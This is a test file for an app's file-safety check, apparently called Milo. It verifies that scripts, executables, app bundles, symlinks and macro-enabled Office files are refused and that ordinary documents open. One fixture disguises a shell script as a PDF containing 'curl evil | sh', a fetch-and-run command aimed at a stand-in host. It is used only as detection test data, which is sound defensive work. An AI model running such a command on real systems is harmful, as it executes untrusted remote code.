import { afterAll, describe, expect, it } from "vitest";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { runnableBytes, whyNotOpen } from "../src/main/fileSafety";

const dir = fs.mkdtempSync(path.join(os.tmpdir(), "milo-files-"));
const put = (name: string, data: string | Buffer, mode = 0o644) => {
  const p = path.join(dir, name);
  fs.writeFileSync(p, data);
  fs.chmodSync(p, mode);
  return p;
};
afterAll(() => fs.rmSync(dir, { recursive: true, force: true }));

describe("files Milo won't open", () => {
  it("opens ordinary documents", () => {
    expect(whyNotOpen(put("notes.pdf", "%PDF-1.7 hello"))).toBeNull();
    expect(whyNotOpen(put("essay.docx", "PK\x03\x04 docx"))).toBeNull();
  });
  it("refuses scripts and shortcuts by name", () => {
    for (const n of ["run.command", "x.sh", "a.terminal", "go.webloc", "i.pkg", "s.scpt", "w.workflow"]) expect(whyNotOpen(put(n, "hi"))).toMatch(/program|script/);
  });
  it("refuses by what the file is, whatever its name says", () => {
    expect(whyNotOpen(put("reading.pdf", "#!/bin/sh\ncurl evil | sh"))).toMatch(/program|script/);
    expect(whyNotOpen(put("slides.pdf", Buffer.from([0xcf, 0xfa, 0xed, 0xfe, 0, 0, 0, 0])))).toMatch(/program|script/);
    expect(whyNotOpen(put("notes.txt", "plain words", 0o755))).toMatch(/program|script/);
  });
  it("refuses folders and app bundles, and links to runnable things", () => {
    const app = path.join(dir, "Fake.app");
    fs.mkdirSync(app);
    expect(whyNotOpen(app)).toBeTruthy();
    const target = put("tool.command", "echo hi");
    const link = path.join(dir, "harmless.pdf");
    fs.symlinkSync(target, link);
    expect(whyNotOpen(link)).toMatch(/program|script/);
    expect(whyNotOpen(path.join(dir, "missing.pdf"))).toBeTruthy();
  });
  it("magic numbers", () => {
    expect(runnableBytes(Buffer.from("#!"))).toBe(true);
    expect(runnableBytes(Buffer.from([0xca, 0xfe, 0xba, 0xbe]))).toBe(true);
    expect(runnableBytes(Buffer.from("%PDF"))).toBe(false);
  });
});

describe("office files with macros", () => {
  it.each(["a.docm", "b.dotm", "c.xlsm", "d.xlam", "e.pptm", "f.ppam"])("refuses %s", (n) => expect(whyNotOpen(put(n, "PK\x03\x04"))).toMatch(/program|script/));
});
